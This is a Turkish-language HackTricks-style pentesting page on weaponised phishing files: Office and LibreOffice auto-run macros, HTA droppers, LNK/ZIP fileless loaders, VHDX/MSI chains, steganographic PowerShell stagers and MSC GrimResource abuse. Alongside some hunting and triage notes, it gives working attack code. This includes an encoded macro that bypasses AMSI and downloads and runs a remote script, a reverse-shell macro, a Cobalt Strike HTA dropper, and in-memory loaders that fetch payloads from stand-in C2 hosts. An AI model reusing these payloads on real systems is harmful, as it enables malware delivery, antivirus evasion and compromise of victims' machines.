# <span class="translation-source-anchor" id="phishing-files--documents"></span>Kimlik Avı Dosyaları ve Belgeleri

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Office Belgeleri

Microsoft Word, bir dosyayı açmadan önce dosya verilerini doğrular. Veri doğrulaması, OfficeOpenXML standardına göre veri yapısının tanımlanması biçiminde gerçekleştirilir. Veri yapısının tanımlanması sırasında bir hata oluşursa analiz edilen dosya açılmaz.

Genellikle makro içeren Word dosyaları `.docm` uzantısını kullanır. Ancak dosya uzantısını değiştirerek dosyayı yeniden adlandırmak ve makro çalıştırma özelliklerini korumak mümkündür.\
Örneğin, RTF dosyaları tasarımları gereği makroları desteklemez; ancak DOCM uzantılı bir dosyanın adı RTF olarak değiştirilirse Microsoft Word tarafından işlenir ve makro çalıştırabilir.\
Aynı dahili yapılar ve mekanizmalar, Microsoft Office paketindeki tüm yazılımlar için geçerlidir (Excel, PowerPoint vb.).

Bazı Office programlarında hangi uzantıların çalıştırılacağını kontrol etmek için aşağıdaki komutu kullanabilirsiniz:

```bash
assoc | findstr /i "word excel powerp"
```

Makro içeren uzak bir şablona başvuran DOCX dosyaları (Dosya – Seçenekler – Eklentiler – Yönet: Şablonlar – Git) makroları da “çalıştırabilir”.

### <span class="translation-source-anchor" id="external-image-load"></span>Harici Görüntü Yükleme

Şuraya gidin: _Ekle --> Hızlı Parçalar --> Alan_\
_**Kategoriler**: Bağlantılar ve Başvurular, **Alan adları**: includePicture ve **Dosya adı veya URL**:_ http://<ip>/whatever

![Office Belgeleri - Harici Görüntü Yükleme: Şuraya gidin: Ekle -- Hızlı Parçalar -- Alan](<../../images/image (155).png>)

Bir belge oluşturmak yerine alınan bir belgeyi analiz etmek için bkz. [VBA makro analizi: gereksiz kod ve UserForm'lar](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Makrolarla Arka Kapı

Belgeden rastgele kod çalıştırmak için makro kullanmak mümkündür.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Otomatik yükleme işlevleri

Ne kadar yaygınlarsa, antivirüs yazılımının bunları tespit etme olasılığı da o kadar yüksektir.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Makro Kod Örnekleri

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Hücrelerde yük parçacıkları bulunan Excel `Workbook_Open`

Bir `.xlsm` makrosu, kodlanmış bir yürütülebilir dosyayı VBA kaynağında değil, çalışma sayfası hücrelerinde tutabilir. Aktarılan örnekte `Workbook_Open`, `Sheets("Sheet 1").Range("D11")` konumundan başlayıp boş bir hücreye ulaşana kadar Base64 verilerini birleştiren, bunların kodunu çözen, `%ProgramData%` altına yazan ve çalıştıran bir yordamı çağırır. Makronun etkinleştirilmiş veya otomatik çalışmasına izin verilmiş olması gerekir; alıntıda yalnızca hücrelerden verinin yeniden oluşturulması gösteriliyor, kod çözme ve dosyaya yazma yardımcıları gösterilmiyor.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

Bildirilen rutin, dosyayı yalnızca `Dir(payload) = ""` olduğunda yazar ve başlatır. Bu yol zaten varsa, sonraki açılışlarda bu iki işlemi de atlar.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Meta verileri elle kaldırma

Belge Denetçisi'ni açmak için **Dosya > Bilgi > Belgeyi İncele > Belgeyi İncele** adımlarını izleyin. **Belge Özellikleri ve Kişisel Bilgiler** seçeneğinin yanındaki **İncele** 'ye, ardından **Tümünü Kaldır** 'a tıklayın.

#### <span class="translation-source-anchor" id="doc-extension"></span>Doc Uzantısı

İşiniz bittiğinde **Farklı kaydetme türü** açılır menüsünü seçin ve biçimi **`.docx`** yerine **Word 97-2003 `.doc`** olarak değiştirin.\
Bunu yapın; çünkü **makroları bir `.docx` dosyasına kaydedemezsiniz** ve makro etkin **`.docm`** uzantısının **çevresinde** bir **damga** vardır (ör. küçük resim simgesinde kocaman bir `!` bulunur ve bazı web/e-posta ağ geçitleri bunları tamamen engeller). Bu nedenle, **eski `.doc` uzantısı en iyi uzlaşmadır**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Kötü Amaçlı Makro Oluşturucular

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Mythic Makro Oluşturucu**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>LibreOffice ODT otomatik çalıştırma makroları (Basic)

LibreOffice Writer belgelerine Basic makroları gömülebilir ve makro **Belgeyi Aç** olayına bağlanarak dosya açıldığında otomatik olarak çalıştırılabilir (Araçlar → Özelleştir → Olaylar → Belgeyi Aç → Makro…).<sup>[[1]](#references)</sup> Basit bir ters kabuk makrosu şöyle görünür:

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Dizelerin içindeki çift tırnaklara (`""`) dikkat edin – LibreOffice Basic, gerçek tırnak işaretlerini kaçırmak için bunları kullanır; bu nedenle `...==""")` ile biten yükler hem iç komutun hem de Shell argümanının parantez ve tırnak dengesini korur.

Teslimat ipuçları:

- `.odt` olarak kaydedin ve açılır açılmaz çalışması için makroyu belge olayına bağlayın.
- `swaks` ile e-posta gönderirken `--attach @resume.odt` kullanın (ek olarak dosya adı metninin değil, dosya baytlarının gönderilmesi için `@` gereklidir). Bu, doğrulama yapmadan rastgele `RCPT TO` alıcılarını kabul eden SMTP sunucularını kötüye kullanırken kritik önem taşır.

## <span class="translation-source-anchor" id="hta-files"></span>HTA Dosyaları

HTA, **HTML ile betik dillerini (VBScript ve JScript gibi) birleştiren** bir Windows programıdır. Kullanıcı arayüzünü oluşturur ve tarayıcının güvenlik modelindeki kısıtlamalara tabi olmadan "tam güvenilir" bir uygulama olarak çalışır.

HTA, genellikle **Internet Explorer** ile birlikte **yüklenen** **`mshta.exe`** kullanılarak çalıştırılır; bu da **`mshta`'nın IE'ye bağlı olduğu** anlamına gelir. Dolayısıyla IE kaldırılmışsa HTA'lar çalıştırılamaz.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>HTML e-postalarda sahte ek kartları

Bir HTML e-posta, gerçek bir ek taşımak yerine sağlayıcının yerel ek önizleme kartını taklit edebilir. Talos, Base64 ile kodlanmış dört satır içi PNG MIME parçasından yeniden oluşturulmuş bir Gmail kartı gözlemledi. Görsel denetim öğesinin tamamı tek bir bağlantı etiketi içine alınmıştı ve `?m=<target-id>` içindeki bir alıcı değeri, alıcı bazında izlemeyi etkinleştiriyordu. Bağlantı `//` ile başlıyordu; `http://` veya `https://` ile değil. Tarayıcılar protokole bağlı bu biçimi çözümler, ancak yalnızca tam nitelikli URL'lerle eşleşen URL çıkarıcıları bunu gözden kaçırabilir.<sup>[[11]](#references)</sup>

Analiz sırasında, görüntülenen ek listesine güvenmek yerine ham MIME içeriğini inceleyin. Satır içi görüntü parçalarının görsel kartı nasıl oluşturduğunu yeniden kurun, kartı çevreleyen bağlantı etiketini belirleyin ve URL'leri çıkarmadan önce protokole bağlı `href` değerlerini standartlaştırın.<sup>[[11]](#references)</sup>

Zarf/başlık gönderen sahteciliği ve DMARC hizalama testleri için [SMTP posta sahteciliğine karşı önlemler](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender) bölümüne bakın.

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>NTLM Kimlik Doğrulamasını Zorlama

**NTLM kimlik doğrulamasını "uzaktan" zorlamanın** birkaç yolu vardır; örneğin kullanıcının erişeceği e-postalara veya HTML'ye **görünmez görseller** ekleyebilirsiniz (HTTP MitM de olabilir mi?). Ya da kurbana, yalnızca **klasörü açarak** **kimlik doğrulamayı** **tetikleyecek** **dosyaların adresini** gönderebilirsiniz.

**Bu fikirleri ve daha fazlasını aşağıdaki sayfalarda inceleyin:**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM Aktarımı

Yalnızca karmayı veya kimlik doğrulamayı çalmakla kalmayıp **NTLM relay saldırıları** da gerçekleştirebileceğinizi unutmayın:

- [**NTLM Relay saldırıları**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (sertifikalara NTLM relay)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>`ftp.exe` ile LNK üzerinden yerel komut hazırlama

Bir kısayol, görsel uzantısıyla gizlenmiş bir metin komut dosyasıyla `ftp.exe -s:icon.ico` işlemini başlatabilir.<sup>[[12]](#references)</sup> `-s:` seçeneği yerel FTP komutlarını okur; Windows 8 ve sonraki sürümlerde bu dosya UTF-8 olarak kodlanmış olmalıdır.<sup>[[13]](#references)</sup> `!` ile başlayan bir satır, komutu FTP sunucusuna göndermeden `cmd /c` üzerinden yerel bir komut çalıştırır. Bu yerel yürütme yolu için FTP bağlantısı gerekmez.<sup>[[14]](#references)</sup> Bildirilen saldırı zincirinde FTP betiği ikinci bir komut dosyasına ulaştı. `!` satırının tamamı önemlidir: `!more res.ico` tek başına dosyayı görüntüler; bir boru hattıyla `cmd`'ye aktarmak ise içeriğini çalıştırır.<sup>[[12]](#references)[[14]](#references)</sup>

Aynı saldırı zincirinde, her güncelleme için yeni bir yürütülebilir dosya yüklemek yerine yazılabilir bir komut dosyasını yeniden okumak üzere yinelenen bir görev kullanıldı. Görev eylemi `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd` şeklindeydi; dosyada çalıştırıldığında yönergeleri alan bir komut bulunuyordu. İlgili bir varyantta, zamanlanmış çalıştırmadan önce yeni bir komut dosyası indirildi. Görev tetiklendiğinde dosya mevcut ve okunabilir olmalıdır; `conhost` görevi yapılandırılmış kullanıcı belirtecinin ötesinde yükseltmez.<sup>[[12]](#references)</sup> Görevlerin işleyişi için [zamanlanmış görev yürütme](../../windows-hardening/lateral-movement/atexec.md) bölümüne bakın.

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>Gizli MSI ve yanıltıcı belge içeren VHDX kısayolu

Bağlanan bir VHDX, aynı birimdeki MSI dosyasını ve yanıltıcı bir e-tabloyu gizlerken görünür bir LNK gösterebilir. Bildirilen saldırı zincirinde LNK, `cmd.exe /c Visa_Details.msi & Attachment-2.xls` komutunu kullandı. `&` ayıracı, yükleyici komutu başarısız olsa bile yanıltıcı belgeyi açar; belgenin açılması yüklemenin başarılı olduğunun kanıtı değildir. Bu, [MSI özel eylemi yürütme](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md) yönteminin bir dağıtım çeşididir; tek başına MSI üzerinden ayrıcalık yükseltme değildir.<sup>[[12]](#references)</sup>

Bu MSI'da `CustomAction.Type` **194** , `Binary` tablosunda saklanan bir EXE'yi (**2**) dönüş kodunu yok sayma (**64**) ve eşzamansız çalışma (**128**) bayraklarıyla birleştirir. **64 + 128** birleşimi, Windows Installer'ın EXE'nin bitmesini beklemediği anlamına gelir; 128 bayrağı tek başına kullanılsaydı dizinin sonunda beklerdi.<sup>[[15]](#references)[[16]](#references)</sup> Yürütmeyi bu gömülü EXE'ye bağlamadan önce eylemin `Source` değerini `Binary` tablosuyla ve `InstallExecuteSequence` içindeki konumunu kontrol edin; yürütmeyi bu gömülü EXE'ye bağlamadan önce.<sup>[[12]](#references)[[15]](#references)</sup> [WebDAV UNC yolu üzerinden uzaktaki bir MSI teslim edilebilir](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), ancak bu farklı bir giriş noktasıdır.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>LNK Yükleyicileri + ZIP İçine Gömülü Yükler (dosyasız zincir)

Son derece etkili kampanyalar, iki meşru yem belge (PDF/DOCX) ve kötü amaçlı bir .lnk içeren bir ZIP gönderir. İşin püf noktası, gerçek PowerShell yükleyicisinin ZIP’in ham baytları içinde benzersiz bir işaretleyiciden sonra saklanması ve .lnk’nin bu yükleyiciyi ayıklayıp tamamen bellekte çalıştırmasıdır.<sup>[[2]](#references)</sup>

.lnk PowerShell tek satırlık komutunun uyguladığı tipik akış:

1) Özgün ZIP’i yaygın konumlarda bulur: Masaüstü, İndirilenler, Belgeler, %TEMP%, %ProgramData% ve geçerli çalışma dizininin üst dizini.
2) ZIP baytlarını okur ve sabit kodlanmış bir işaretleyici arar (ör. xFIQCV). İşaretleyiciden sonraki her şey gömülü PowerShell yüküdür.
3) ZIP’i %ProgramData% konumuna kopyalar, orada çıkarır ve meşru görünmek için yem .docx dosyasını açar.
4) Geçerli işlem için AMSI'yi atla: `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Sonraki aşamanın gizlemesini kaldırır (ör. tüm # karakterlerini siler) ve bellekte çalıştırır.

Gömülü aşamayı ayıklayıp çalıştırmaya yönelik örnek PowerShell iskeleti:

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Notlar
- Dağıtımda sıklıkla itibarlı PaaS alt etki alanları kötüye kullanılır (ör. *.herokuapp.com) ve yükler koşula bağlanabilir (IP/UA bilgisine göre zararsız ZIP’ler sunulur).
- Sonraki aşama, genellikle base64/XOR kabuk kodunun şifresini çözer ve disk üzerindeki izleri en aza indirmek için bunu Reflection.Emit + VirtualAlloc aracılığıyla çalıştırır.

Aynı zincirde kullanılan kalıcılık yöntemi
- Microsoft Web Browser denetiminin COM TypeLib ele geçirmesi; böylece IE/Explorer veya bu denetimi gömen herhangi bir uygulama yükü otomatik olarak yeniden başlatır.<sup>[[2]](#references)[[4]](#references)</sup> Ayrıntılara ve kullanıma hazır komutlara buradan ulaşabilirsiniz:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- Arşiv verisinin sonuna eklenmiş ASCII işaretleyici dizesini (ör. xFIQCV) içeren ZIP dosyaları.
- ZIP’i bulmak için üst dizinleri/kullanıcı klasörlerini tarayan ve bir yem belgeyi açan .lnk.
- `[System.Management.Automation.AmsiUtils]::amsiInitFailed` aracılığıyla AMSI'yi kurcalama.
- Güvenilir PaaS etki alanlarında barındırılan bağlantılarla sona eren, uzun süredir devam eden iş yazışmaları.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>Önce LNK yemiyle aşamalı yükleme → zamanlanmış görevle kalıcılık → güvenilir CPL yan yüklemesi

Tekrarlanan başka bir örüntü, arka planda gerçek zinciri hazırlarken zararsız bir tuzağı hemen açan **belge görünümündeki bir `.lnk`** dosyasıdır.<sup>[[3]](#references)</sup>

Gözlemlenen iş akışı:
1. Kısayol **PDF kılığına girer** ve gizlenmiş bir PowerShell indiricisi başlatmak için `conhost.exe` veya benzeri bir aracı kullanır.
2. PowerShell, bariz belirteçleri (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`) parçalar; bu nedenle `iwr`, `gci`, `ren`, `cpi` veya `schtasks` arayan basit tespit yöntemleri komutu gözden kaçırır.
3. Aşama yükleyicisi önce **yem belgeyi indirir**, kurbanın görmesi için açar ve ardından kötü amaçlı dosyaları arka planda yeniden oluşturur.
4. Yükler **önemsiz uzantılarla** yazılabilir ve ardından dolgu karakterleri kaldırılarak yeniden adlandırılabilir; böylece belirgin `.exe` / `.cpl` dosyalarının ortaya çıkması geciktirilir.
5. Kalıcılık, kullanıcı tarafından yazılabilir bir konumdaki güvenilir bir ana makine ikilisini başlatan **dakika tabanlı zamanlanmış bir görev** ile sağlanır.

Bu örüntü için en temel avlanma ipuçları:

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Tanımaya değer bir hazırlık dizin düzeni şöyledir:
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` veya `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>İkinci aşama neden gizlidir?

Rapid7 vaka incelemesinde, zamanlanmış görev `C:\Users\Public\` konumundan tekrar tekrar **`Fondue.exe`** dosyasını başlattı. Yanına **`APPWIZ.cpl`** yerleştirilip **`RunFODW`** dışa aktarıldığı için, güvenilir Microsoft ikilisi meşru sistem kopyası yerine saldırganın CPL dosyasını yan yükledi.

CPL daha sonra şunları yapar:
- `C:\Windows\Tasks\editor.dat` konumundan bir **AES-256-CBC** blob'u okur
- Bunu **Windows CNG / `bcrypt.dll`** aracılığıyla çözer
- Yürütülebilir bellek ayırır ve şifre çözülmüş kabuk kodunu kopyalar
- Kabuk kodu işaretçisini **`EnumUILanguagesW`** için geri çağırım işlevi olarak vererek dolaylı biçimde yürütür

Bu son adım ayrıca avlanmaya değer: kötü amaçlı yazılımlar genellikle doğrudan bir `((void(*)())buf)()` sıçramasından kaçınır ve bunun yerine yürütmeyi devretmek için **meşru, geri çağırım alan bir WinAPI** 'yi kötüye kullanır.

Bu kampanyadaki şifresi çözülmüş yük, **Donut** kabuk koduydu; bu kod daha sonra son PE'yi tamamen belleğe eşledi ve yürütmeyi devretmeden önce geçerli işlemde **AMSI/WLDP/ETW** yamaladı. Yan yükleme ve bellekte kalan son işleme hakkında daha ayrıntılı notlar için:

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Pratik avlanma noktaları:
- `.lnk` dosyasının `powershell.exe` veya `conhost.exe` başlatmasının ardından ekranda görünen bir sahte belge.
- **`C:\Users\Public\`** konumuna kısa süreli indirmelerin ardından anlamsız uzantılardan hemen yeniden adlandırma.
- **Kullanıcı tarafından yazılabilir dizinlerden** çalışan ve `GoogleErrorReport` gibi sıradan adlara sahip zamanlanmış görevler.
- Aynı sistem dışı dizinden **`.cpl` / `.dll`** dosyalarını yükleyen güvenilir ikililer.
- **`C:\Windows\Tasks\`** altına yazılan ve ardından yan yüklenmiş modül tarafından okunan Base64 metin blob'ları.

Doğrudan uzak uygulama yükleme için, yerel CPL yan yüklemesi yerine [WebDAV üzerinden Denetim Masası uygulamaları](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav) konusuna bakın.

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Görüntülere yerleştirilmiş, steganografi sınırlayıcılarıyla ayrılmış yükler (PowerShell hazırlayıcısı)

Yakın tarihli yükleyici zincirleri, kodu çözüp Base64 PowerShell hazırlayıcısını çalıştıran, gizlenmiş bir JavaScript/VBS sunar. Bu hazırlayıcı, benzersiz başlangıç/bitiş işaretleyicileri arasında düz metin olarak gizlenmiş Base64 kodlu bir .NET DLL içeren bir görüntü (genellikle GIF) indirir. Betik bu sınırlayıcıları arar (sahada görülen örnekler: «<<sudo_png>> … <<sudo_odt>>>»), aradaki metni çıkarır, Base64 kodunu baytlara çözer, derlemeyi belleğe yükler ve bilinen bir giriş yöntemini C2 URL’siyle çağırır.<sup>[[5]](#references)</sup>

İş akışı
- Aşama 1: Arşivlenmiş JS/VBS indiricisi → gömülü Base64 kodunu çözer → -nop -w hidden -ep bypass ile PowerShell hazırlayıcısını başlatır.
- Aşama 2: PowerShell hazırlayıcısı → görüntüyü indirir, işaretçilerle sınırlandırılmış Base64 kodunu ayıklar, .NET DLL’sini belleğe yükler ve yöntemini (ör. VAI) C2 URL’sini ve seçenekleri ileterek çağırır.
- Aşama 3: Yükleyici son yükü alır ve genellikle güvenilir bir ikili dosyanın (çoğunlukla MSBuild.exe) içine süreç boşaltma yoluyla enjekte eder.<sup>[[7]](#references)[[8]](#references)</sup> Süreç boşaltma ve güvenilir yardımcı programları vekil olarak kullanarak kod yürütme hakkında daha fazla bilgiye buradan ulaşabilirsiniz:

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

Bir görüntüden DLL ayıklamak ve .NET yöntemini bellekte çağırmak için PowerShell örneği:

<details>
<summary>PowerShell steganografik yük çıkarıcısı ve yükleyicisi</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Notlar
- Bu, ATT&CK T1027.003’tür (steganografi/işaretçi gizleme).<sup>[[6]](#references)</sup> İşaretçiler kampanyalara göre değişir.
- Derleme yüklenmeden önce genellikle AMSI/ETW atlatma ve dizelerin gizliliğini kaldırma işlemleri uygulanır.
- Avcılık: İndirilen görüntülerde bilinen sınırlayıcıları tarayın; görüntülere erişip hemen ardından Base64 bloklarının kodunu çözen PowerShell süreçlerini belirleyin.

Ayrıca stego araçlarına ve ayıklama tekniklerine bakın:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>JS/VBS indiricileri → Base64 PowerShell hazırlığı

Tekrarlanan bir ilk aşamada, bir arşiv içinde teslim edilen küçük ve yoğun biçimde gizlenmiş bir `.js` veya `.vbs` dosyası bulunur. Tek amacı, gömülü bir Base64 dizgesini çözmek ve sonraki aşamayı HTTPS üzerinden başlatmak üzere `-nop -w hidden -ep bypass` parametreleriyle PowerShell’i çalıştırmaktır.<sup>[[5]](#references)</sup>

İskelet mantığı (soyut):
- Kendi dosyasının içeriğini oku
- Önemsiz dizeler arasındaki Base64 bloğunu bul
- ASCII PowerShell’e çöz
- `wscript.exe`/`cscript.exe` kullanarak `powershell.exe` çağrısıyla çalıştır

Avlanma ipuçları
- Komut satırında `powershell.exe` ile `-enc`/`FromBase64String` çalıştıran arşivlenmiş JS/VBS ekleri.
- Kullanıcı geçici dizin yollarından `wscript.exe` tarafından başlatılan `powershell.exe -nop -w hidden`.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>Yürütme kapsayıcıları olarak MSC belgeleri (GrimResource)

Microsoft Yönetim Konsolu dosyaları (`.msc`), normalde `mmc.exe` tarafından açılan XML konsol tanımlarıdır. **GrimResource** , eski bir XSS ilkelini içeren `StringTable` kaynağına yönelik bir `apds.dll` başvurusunu kötüye kullanır; böylece kullanıcı hazırlanmış konsolu açtığında JavaScript `mmc.exe` içinde çalışır. Gözlemlenen örnekler, olağan Office makrosu yolunu kullanmadan bir .NET yükünü başlatmak için `transformNode` tabanlı gizlemeyi **DotNetToJScript** ile birleştiriyordu.<sup>[[9]](#references)</sup>

Statik ilk inceleme için güvenilmeyen bir MSC dosyasını metin olarak ele alın ve dosyaya **çift tıklamayın** :<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Yüksek sinyalli çalışma zamanı göstergeleri; `mmc.exe`'nin CLR'ı veya betik bileşenlerini yüklemesi, ağ bağlantıları kurması ya da `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` veya beklenmeyen bir yürütülebilir dosya başlatmasıdır. Biçim meşru olduğundan, tespitler her MSC dosyasını engellemek yerine **kaynağı + şüpheli XML/betik içeriğini + `mmc.exe` davranışını** ilişkilendirmelidir.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>PDF/QR yönlendirmeleri ve yükün koşullu sunulması

